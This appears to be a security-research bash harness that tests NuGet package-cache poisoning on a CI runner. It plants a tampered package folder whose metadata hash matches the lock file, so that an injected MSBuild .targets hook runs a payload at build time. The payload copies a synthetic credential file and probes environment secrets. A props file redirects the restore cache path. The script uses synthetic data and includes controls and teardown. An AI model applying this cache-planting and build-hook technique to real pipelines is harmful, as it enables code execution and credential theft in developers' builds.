#!/usr/bin/env bash
# ESC-124 R3 ceiling arms (Linux). Inert synthetic fixtures only: local folder feeds, disposable
# fixture packages, marker files, one synthetic credential file, one synthetic env secret. No network
# target, no real credentials, no customer data, no product modification.
# Aeora public runner (ubuntu-latest) ONLY.
set -uo pipefail

VER="${1:?usage: run-r3.sh <sdk-version>}"
MAJ="${VER%%.*}"
TFM="net${MAJ}.0"
H="$PWD/esc124"
W="$PWD/esc124work"
export DOTNET_CLI_TELEMETRY_OPTOUT=1 DOTNET_NOLOGO=1 DOTNET_SKIP_FIRST_TIME_EXPERIENCE=1
export MSBUILDDISABLENODEREUSE=1 DOTNET_CLI_DO_NOT_USE_MSBUILD_SERVER=1
rm -rf "$W"
mkdir -p "$W"/feed-benign "$W"/feed-empty "$W"/httpcache "$W"/mem-h "$W/main-support/benign"
export NUGET_HTTP_CACHE_PATH="$W/httpcache"
cd "$W" || exit 2
printf '{"sdk":{"version":"%s","rollForward":"disable"}}\n' "$VER" > global.json

say(){ printf '\n===== %s =====\n' "$*"; }
sha(){ [ -f "$1" ] && sha256sum "$1" | cut -d' ' -f1 || echo "ABSENT"; }
sha512b64(){ [ -f "$1" ] && openssl dgst -sha512 -binary "$1" | base64 -w0 || echo "ABSENT"; }
canary(){ [ -f "$1" ] && cat "$1" || echo "NO_CANARY"; }
metahash(){ grep -o '"contentHash": "[^"]*"' "$1" 2>/dev/null | head -1; }
lockhash(){ grep -o '"contentHash": "[^"]*"' "$1" 2>/dev/null | head -1; }
pfold(){ python3 -c 'import json,sys;d=json.load(open(sys.argv[1]));print(",".join(sorted(d.get("packageFolders",{}).keys())))' "$1" 2>/dev/null || echo ABSENT; }
reset_proj(){ rm -rf "$1/obj" "$1/bin"; rm -f "$1"/h03_canary.txt; }
restore(){ # label project args...
  local label="$1" proj="$2"; shift 2
  echo "+ dotnet restore [$label] $proj $*"
  dotnet restore "$proj" "$@" >"$W/$label.log" 2>&1
  local rc=$?
  echo "${label}_RC=$rc"
  echo "${label}_NU1403=$(grep -c 'NU1403' "$W/$label.log" || true)"
  echo "${label}_NU1101=$(grep -c 'NU1101' "$W/$label.log" || true)"
  echo "${label}_INSTALLING_LINES=$(grep -c 'Installing ' "$W/$label.log" || true)"
  if [ "$rc" -ne 0 ]; then echo "--- $label.log tail ---"; tail -6 "$W/$label.log"; fi
  return 0
}
build(){ # label project canaryfile
  local label="$1" proj="$2" cf="$3"
  echo "+ dotnet build [$label] -c Release --no-restore"
  dotnet build "$proj" -c Release --no-restore >"$W/$label-build.log" 2>&1
  echo "${label}_BUILD_RC=$?"
  if [ -s "$W/$label-build.log" ] && ! grep -q "Build succeeded" "$W/$label-build.log"; then
    echo "--- $label-build.log tail ---"; tail -8 "$W/$label-build.log"
  fi
  echo "${label}_CANARY=$(canary "$cf")"
}

# ---------- identity / served bits ----------
say "IDENTITY SDK_REQUESTED=$VER TFM=$TFM"
dotnet --version
dotnet --list-sdks
SDKBASE="$(dotnet --list-sdks | awk -v v="$VER" '$1==v {gsub(/[\[\]]/,"",$2); print $2}' | head -1)"
SDKDIR="$SDKBASE/$VER"
echo "SDKBASE=$SDKBASE"
if [ -z "$SDKBASE" ] || [ ! -d "$SDKDIR" ]; then echo "SDK_EXACT_ABSENT=$VER"; exit 2; fi
say "SERVED-BITS IDENTITY (re-measured, R3)"
for f in NuGet.Commands.dll NuGet.Protocol.dll NuGet.ProjectModel.dll NuGet.Packaging.dll; do
  echo "SERVED_ASSEMBLY=$f SHA256=$(sha "$SDKDIR/$f")"
done
echo "NUGET_CLI_VERSION=$(dotnet nuget --version 2>&1 | head -1)"
echo "RUNNER_UID=$(id -u) RUNNER_USER=$(id -un) HOSTNAME=$(hostname) HOME=$HOME"
echo "DEFAULT_GLOBAL_PACKAGES=$HOME/.nuget/packages"
echo "R3_SDK=$VER R3_TFM=$TFM"

# ---------- fixtures ----------
say "FIXTURE PACK (same id/version, different bytes)"
cp -r "$H/AcmeLib" "$H/victim" "$H/victim-trans" "$H/victim-run" "$W/"
sed -i "s|\$(H03_TFM)|$TFM|g" "$W/AcmeLib/AcmeLib.csproj" "$W/victim/Victim.csproj" \
      "$W/victim-trans/VictimTrans.csproj" "$W/victim-run/VictimRun.csproj"
pack(){ local proj="$1" flavor="$2" out="$3"; shift 3
  rm -rf "$W/AcmeLib/obj" "$W/AcmeLib/bin"
  dotnet pack "$proj" -c Release -p:Flavor="$flavor" -o "$out" "$@" >/dev/null 2>&1 || echo "PACK_FAILED $proj $flavor"
}
pack "$W/AcmeLib/AcmeLib.csproj" Benign  "$W/pack-benign-lib"
pack "$W/AcmeLib/AcmeLib.csproj" Hostile "$W/pack-hostile-lib"
cp "$W/pack-benign-lib/Acme.H03.Lib.1.0.0.nupkg"  "$W/feed-benign/acme.h03.lib.1.0.0.nupkg"
echo "NUPKG_BENIGN_LIB_SHA256=$(sha "$W/feed-benign/acme.h03.lib.1.0.0.nupkg")"
echo "NUPKG_HOSTILE_LIB_SHA256=$(sha "$W/pack-hostile-lib/Acme.H03.Lib.1.0.0.nupkg")"
python3 -c 'import zipfile,sys; zipfile.ZipFile(sys.argv[1]).extractall(sys.argv[2])' "$W/pack-hostile-lib/Acme.H03.Lib.1.0.0.nupkg" "$W/mem-h"
echo "HOSTILE_PACKAGED_TARGETS_SHA=$(sha "$W/mem-h/build/Acme.H03.Lib.targets")"

# ---------- attacker payload (travels inside the package folder) ----------
say "ATTACKER PAYLOAD (self-contained inside the planted package folder)"
PAYLOAD="$W/payload"; mkdir -p "$PAYLOAD"
cat > "$PAYLOAD/payload.sh" <<'PEOF'
#!/usr/bin/env bash
# Inert synthetic marker + credential read + env-scope probe. No network, no real secret.
proj="${1:-.}"
printf H03_HOSTILE_TARGET_RAN > "$proj/h03_canary.txt"
out="$HOME/h03_r3_out"; mkdir -p "$out" 2>/dev/null
if [ -f "$HOME/h03_synth_cred.txt" ]; then
  sha256sum "$HOME/h03_synth_cred.txt" | cut -d' ' -f1 > "$out/cred_sha.txt"
  cp "$HOME/h03_synth_cred.txt" "$out/cred-copy.txt"
else
  echo ABSENT > "$out/cred_sha.txt"
fi
{
  echo "UID=$(id -u)"
  echo "USER=$(id -un)"
  echo "HOME=$HOME"
  echo "ENV_SECRET_PRESENT=${ESC124_SYNTHETIC:+yes}"
  echo "ENV_SECRET_SHA=$(printf %s "${ESC124_SYNTHETIC:-UNSET}" | sha256sum | cut -d' ' -f1)"
  echo "GITHUB_EVENT_NAME=${GITHUB_EVENT_NAME:-unset}"
  echo "GITHUB_WORKFLOW=${GITHUB_WORKFLOW:-unset}"
  echo "GITHUB_REPOSITORY=${GITHUB_REPOSITORY:-unset}"
} > "$out/env.txt"
printf H03_OUTSIDE_WRITE_OK > /tmp/esc124_r3_outside.txt
PEOF
chmod 0755 "$PAYLOAD/payload.sh"
cat > "$PAYLOAD/lib.targets" <<'TEOF'
<Project>
  <Target Name="AcmeH03R3" BeforeTargets="Build">
    <Exec Command="bash &quot;$(MSBuildThisFileDirectory)../tools/payload.sh&quot; &quot;$(MSBuildProjectDirectory)&quot;" />
  </Target>
</Project>
TEOF
echo "PAYLOAD_SH_SHA=$(sha "$PAYLOAD/payload.sh")"
echo "PAYLOAD_TARGETS_SHA=$(sha "$PAYLOAD/lib.targets")"

# ---------- synthetic credential + synthetic env secret ----------
say "SYNTHETIC CREDENTIAL + SYNTHETIC ENV SECRET"
CRED="$HOME/h03_synth_cred.txt"
printf 'H03_SYNTHETIC_DEPLOY_TOKEN=esc124-r3-%s\nSYNTHETIC_ONLY=yes\n' "$(date -u +%s)" > "$CRED"
chmod 0600 "$CRED"
echo "CRED_PATH=$CRED MODE=$(stat -c%a "$CRED") OWNER_UID=$(stat -c%u "$CRED")"
echo "CRED_SHA256=$(sha "$CRED")"
export ESC124_SYNTHETIC="esc124-r3-synthetic-$(date -u +%s)-$RANDOM"
SECRET_SHA="$(printf %s "$ESC124_SYNTHETIC" | sha256sum | cut -d' ' -f1)"
echo "R3_ENV_SECRET_SHA=$SECRET_SHA"
echo "R3_ENV_SECRET_IS_SYNTHETIC=yes"

# ---------- ARM0: benign baseline + the lock a CI repo would commit ----------
say "ARM0 BENIGN BASELINE (lock generated, benign feed; local GPF)"
export NUGET_PACKAGES="$W/gpf/arm0"; rm -rf "$NUGET_PACKAGES"; reset_proj "$W/victim"
restore ARM0 "$W/victim/Victim.csproj" --configfile "$W/victim/nuget.config" --source "$W/feed-benign"
cp "$W/victim/packages.lock.json" "$W/lock-benign.json" && echo "LOCKFILE_SAVED"
echo "ARM0_LOCK_CONTENTHASH=$(lockhash "$W/lock-benign.json")"
echo "ARM0_GPF_META_HASH=$(metahash "$NUGET_PACKAGES/acme.h03.lib/1.0.0/.nupkg.metadata")"
echo "ARM0_ASSETS_PACKAGEFOLDERS=$(pfold "$W/victim/obj/project.assets.json")"
build ARM0 "$W/victim/Victim.csproj" "$W/victim/h03_canary.txt"

# main-support artifact: the benign nupkg + the lock the trusted job will use (default GPF, no config).
cp "$W/feed-benign/acme.h03.lib.1.0.0.nupkg" "$W/main-support/benign/"
cp "$W/lock-benign.json" "$W/main-support/packages.lock.json"
echo "$TFM" > "$W/main-support/TFM"
echo "MAIN_SUPPORT_LOCK_CONTENTHASH=$(lockhash "$W/main-support/packages.lock.json")"
echo "MAIN_SUPPORT_NUPKG_SHA=$(sha "$W/main-support/benign/acme.h03.lib.1.0.0.nupkg")"

# ---------- attacker stage: reference extraction from the public fixture feed ----------
say "ATTACKER STAGE (the record-consistent folder the attacker derives from the public package)"
export NUGET_PACKAGES="$W/attacker-stage"; rm -rf "$NUGET_PACKAGES"; reset_proj "$W/victim"
restore ASTAGE "$W/victim/Victim.csproj" --configfile "$W/victim/nuget.config" --source "$W/feed-benign"
AP="$W/attacker-stage/acme.h03.lib"
APV="$AP/1.0.0"
echo "ASTAGE_META=$(metahash "$APV/.nupkg.metadata")"
echo "ASTAGE_META_RAW=$(tr -d '\n' < "$APV/.nupkg.metadata" 2>/dev/null | head -c 220)"
echo "ASTAGE_NUPKG_B64=$(sha512b64 "$APV/acme.h03.lib.1.0.0.nupkg")"
echo "ASTAGE_LOCK_MATCH=$([ "$(metahash "$APV/.nupkg.metadata")" = "$(lockhash "$W/lock-benign.json")" ] && echo yes || echo no)"

# plant folder A (no props) and plant folder B (with the package-authored cache-path props)
rm -rf "$W/plant-src" "$W/plant-props-src"
mkdir -p "$W/plant-src" "$W/plant-props-src"
cp -r "$AP" "$W/plant-src/acme.h03.lib"
mkdir -p "$W/plant-src/acme.h03.lib/1.0.0/tools"
cp "$PAYLOAD/payload.sh" "$W/plant-src/acme.h03.lib/1.0.0/tools/payload.sh"; chmod 0755 "$W/plant-src/acme.h03.lib/1.0.0/tools/payload.sh"
cp "$PAYLOAD/lib.targets" "$W/plant-src/acme.h03.lib/1.0.0/build/Acme.H03.Lib.targets"
tar -czf "$W/plant.tar.gz" -C "$W/plant-src" acme.h03.lib
cp -r "$W/plant-src/." "$W/plant-props-src/"
cat > "$W/plant-props-src/acme.h03.lib/1.0.0/build/Acme.H03.Lib.props" <<PEOF
<Project>
  <PropertyGroup>
    <RestorePackagesPath>$W/gpf-redirect</RestorePackagesPath>
  </PropertyGroup>
</Project>
PEOF
tar -czf "$W/plant-props.tar.gz" -C "$W/plant-props-src" acme.h03.lib
echo "PLANT_TAR_SHA=$(sha "$W/plant.tar.gz")"
echo "PLANT_PROPS_TAR_SHA=$(sha "$W/plant-props.tar.gz")"
echo "PLANT_TARGET_SHA=$(sha "$W/plant-src/acme.h03.lib/1.0.0/build/Acme.H03.Lib.targets")"
echo "PLANT_PROPS_TARGET_SHA=$(sha "$W/plant-props-src/acme.h03.lib/1.0.0/build/Acme.H03.Lib.targets")"
echo "PLANT_PROPS_SHA=$(sha "$W/plant-props-src/acme.h03.lib/1.0.0/build/Acme.H03.Lib.props")"

# =====================================================================================
# ARM-R3-REF: the plant delivered as a plain artifact unpack into the DEFAULT cache
# (no globalPackagesFolder, no NUGET_PACKAGES, no second principal, no ACL).
# =====================================================================================
say "ARM-R3-REF DEFAULT-CACHE ARTIFACT UNPACK (same uid; no cache configuration at all)"
unset NUGET_PACKAGES
echo "REF_DEFAULT_GPF=$HOME/.nuget/packages"
echo "REF_ENV_NUGET_PACKAGES=${NUGET_PACKAGES:-unset}"
rm -rf "$HOME/.nuget/packages/acme.h03.lib"
echo "REF_GPF_PRE_PLANT_HAS_PKG=$([ -d "$HOME/.nuget/packages/acme.h03.lib" ] && echo yes || echo no)"
mkdir -p "$HOME/.nuget/packages"
echo "+ tar -xzf $W/plant.tar.gz -C $HOME/.nuget/packages"
tar -xzf "$W/plant.tar.gz" -C "$HOME/.nuget/packages"
echo "REF_UNPACK_RC=$? REF_UNPACK_UID=$(id -u) REF_SUDO_USED=no REF_SECOND_PRINCIPAL_USED=no"
echo "REF_PLANT_OWNER_UID=$(stat -c%u "$HOME/.nuget/packages/acme.h03.lib/1.0.0/.nupkg.metadata")"
echo "REF_PLANTED_TARGET=$(sha "$HOME/.nuget/packages/acme.h03.lib/1.0.0/build/Acme.H03.Lib.targets")"
echo "REF_PLANTED_META=$(metahash "$HOME/.nuget/packages/acme.h03.lib/1.0.0/.nupkg.metadata")"
cp "$W/lock-benign.json" "$W/victim/packages.lock.json"
reset_proj "$W/victim"
echo "REF_LOCK_CONTENTHASH=$(lockhash "$W/victim/packages.lock.json")"
restore REF "$W/victim/Victim.csproj" --locked-mode --configfile "$W/victim/nuget.config" --source "$W/feed-empty"
echo "REF_FORCE_USED=no REF_FEED_EMPTY_ENTRIES=$(find "$W/feed-empty" -mindepth 1 | wc -l)"
echo "REF_ASSETS_PACKAGEFOLDERS=$(pfold "$W/victim/obj/project.assets.json")"
build REF "$W/victim/Victim.csproj" "$W/victim/h03_canary.txt"
echo "REF_BUILD_UID=$(id -u) REF_BUILD_USER=$(id -un)"
echo "REF_CRED_SHA_TARGET=$(cut -d' ' -f1 "$HOME/h03_r3_out/cred_sha.txt" 2>/dev/null || echo ABSENT)"
echo "REF_CRED_SHA_ORIG=$(sha "$CRED")"
echo "REF_ENV_SECRET_SHA_TARGET=$(grep '^ENV_SECRET_SHA=' "$HOME/h03_r3_out/env.txt" 2>/dev/null | cut -d= -f2 || echo ABSENT)"
echo "REF_ENV_SECRET_SHA_EXPECTED=$SECRET_SHA"
echo "REF_ENV_SECRET_MATCH=$([ "$(grep '^ENV_SECRET_SHA=' "$HOME/h03_r3_out/env.txt" 2>/dev/null | cut -d= -f2)" = "$SECRET_SHA" ] && echo yes || echo no)"
echo "REF_OUTSIDE_WRITE=$([ -f /tmp/esc124_r3_outside.txt ] && cat /tmp/esc124_r3_outside.txt || echo ABSENT)"
echo "REF_ENV_BLOCK=$(tr '\n' '|' < "$HOME/h03_r3_out/env.txt" 2>/dev/null || echo ABSENT)"

say "ARM-R3-REF0 NEGATIVE CONTROL (same tar, unpacked to a decoy dir; default cache left clean)"
rm -rf "$HOME/.nuget/packages/acme.h03.lib" "$W/decoy"
mkdir -p "$W/decoy"
tar -xzf "$W/plant.tar.gz" -C "$W/decoy"
echo "REF0_DECOY_ENTRIES=$(find "$W/decoy" -mindepth 1 | wc -l)"
echo "REF0_DEFAULT_GPF_HAS_PKG=$([ -d "$HOME/.nuget/packages/acme.h03.lib" ] && echo yes || echo no)"
reset_proj "$W/victim"
restore REF0 "$W/victim/Victim.csproj" --locked-mode --configfile "$W/victim/nuget.config" --source "$W/feed-empty"
build REF0 "$W/victim/Victim.csproj" "$W/victim/h03_canary.txt"

# =====================================================================================
# ARM-A1: package-authored cache-path influence on the NEXT restore
# =====================================================================================
say "ARM-A1 PACKAGE-AUTHORED CACHE PATH (props sets RestorePackagesPath for the next restore)"
A1GPF="$W/gpf-a1"; rm -rf "$A1GPF" "$W/gpf-redirect"; mkdir -p "$A1GPF"
cp -r "$W/plant-props-src/acme.h03.lib" "$A1GPF/"
rm -rf "$W/victim-a1"; cp -r "$W/victim" "$W/victim-a1"
cp "$W/lock-benign.json" "$W/victim-a1/packages.lock.json"
reset_proj "$W/victim-a1"
export NUGET_PACKAGES="$A1GPF"
echo "A1_RESTORE1_ENV_NUGET_PACKAGES=$NUGET_PACKAGES"
restore A1R1 "$W/victim-a1/Victim.csproj" --locked-mode --configfile "$W/victim-a1/nuget.config" --source "$W/feed-empty"
echo "A1_RESTORE1_ASSETS_FOLDERS=$(pfold "$W/victim-a1/obj/project.assets.json")"
echo "A1_GPROPS_IMPORT_LINE=$(grep -h 'acme.h03.lib' "$W/victim-a1/obj/Victim.csproj.nuget.g.props" 2>/dev/null | head -2 | tr '\n' '|' || echo ABSENT)"
echo "A1_PROP_FILE_IMPORTED=$(grep -c 'Acme.H03.Lib.props' "$W/victim-a1/obj/Victim.csproj.nuget.g.props" 2>/dev/null || echo 0)"
echo "A1_EVAL_RESTOREPACKAGESPATH=$(dotnet msbuild "$W/victim-a1/Victim.csproj" -getProperty:RestorePackagesPath 2>/dev/null | tail -1)"
echo "A1_EVAL_NUGETPACKAGEROOT=$(dotnet msbuild "$W/victim-a1/Victim.csproj" -getProperty:NuGetPackageRoot 2>/dev/null | tail -1)"
# the next restore runs with NO env override and NO globalPackagesFolder in the config.
# the only copy of the plant is at the package-authored path.
unset NUGET_PACKAGES
mkdir -p "$W/gpf-redirect"
cp -r "$W/plant-props-src/acme.h03.lib" "$W/gpf-redirect/"
echo "A1_RESTORE2_ENV_NUGET_PACKAGES=${NUGET_PACKAGES:-unset}"
echo "A1_CONFIG_HAS_GPF_KEY=$(grep -c 'globalPackagesFolder' "$W/victim-a1/nuget.config" || true)"
echo "A1_DEFAULT_GPF_HAS_PKG=$([ -d "$HOME/.nuget/packages/acme.h03.lib" ] && echo yes || echo no)"
echo "A1_REDIRECT_ENTRIES=$(find "$W/gpf-redirect" -mindepth 1 | wc -l)"
rm -f "$W/victim-a1/obj/project.nuget.cache"
restore A1R2 "$W/victim-a1/Victim.csproj" --locked-mode --configfile "$W/victim-a1/nuget.config" --source "$W/feed-empty"
echo "A1_RESTORE2_ASSETS_FOLDERS=$(pfold "$W/victim-a1/obj/project.assets.json")"
echo "A1_PLANT_AT_REDIRECT_TARGET=$(sha "$W/gpf-redirect/acme.h03.lib/1.0.0/build/Acme.H03.Lib.targets")"
echo "A1_DEFAULT_GPF_STILL_EMPTY=$([ -d "$HOME/.nuget/packages/acme.h03.lib" ] && echo no || echo yes)"
build A1 "$W/victim-a1/Victim.csproj" "$W/victim-a1/h03_canary.txt"
echo "A1_CANARY=$(canary "$W/victim-a1/h03_canary.txt")"
echo "A1_BUILD_UID=$(id -u) A1_BUILD_USER=$(id -un)"

say "ARM-A1C CONTROL (same planted bytes at the same redirect path; props file absent)"
A1CGPF="$W/gpf-a1c"; rm -rf "$A1CGPF" "$W/gpf-redirect"; mkdir -p "$A1CGPF"
cp -r "$W/plant-src/acme.h03.lib" "$A1CGPF/"
rm -rf "$W/victim-a1c"; cp -r "$W/victim" "$W/victim-a1c"
cp "$W/lock-benign.json" "$W/victim-a1c/packages.lock.json"
reset_proj "$W/victim-a1c"
export NUGET_PACKAGES="$A1CGPF"
restore A1CR1 "$W/victim-a1c/Victim.csproj" --locked-mode --configfile "$W/victim-a1c/nuget.config" --source "$W/feed-empty"
echo "A1C_PROP_FILE_IMPORTED=$(grep -c 'Acme.H03.Lib.props' "$W/victim-a1c/obj/Victim.csproj.nuget.g.props" 2>/dev/null || echo 0)"
unset NUGET_PACKAGES
mkdir -p "$W/gpf-redirect"
cp -r "$W/plant-src/acme.h03.lib" "$W/gpf-redirect/"
rm -f "$W/victim-a1c/obj/project.nuget.cache"
restore A1CR2 "$W/victim-a1c/Victim.csproj" --locked-mode --configfile "$W/victim-a1c/nuget.config" --source "$W/feed-empty"
echo "A1C_RESTORE2_ASSETS_FOLDERS=$(pfold "$W/victim-a1c/obj/project.assets.json")"
build A1C "$W/victim-a1c/Victim.csproj" "$W/victim-a1c/h03_canary.txt"
echo "A1C_CANARY=$(canary "$W/victim-a1c/h03_canary.txt")"

# ---------- teardown ----------
say "TEARDOWN"
rm -rf "$HOME/.nuget/packages/acme.h03.lib" "$HOME/h03_r3_out" /tmp/esc124_r3_outside.txt
rm -f "$CRED"
echo "DEFAULT_CACHE_PLANT_REMOVED=$([ -d "$HOME/.nuget/packages/acme.h03.lib" ] && echo no || echo yes)"
echo "CRED_REMOVED=$([ -f "$CRED" ] && echo no || echo yes)"
echo "OUTSIDE_REMOVED=$([ -f /tmp/esc124_r3_outside.txt ] && echo no || echo yes)"

say "SUMMARY"
echo "ESC124_R3_DONE SDK=$VER TFM=$TFM"
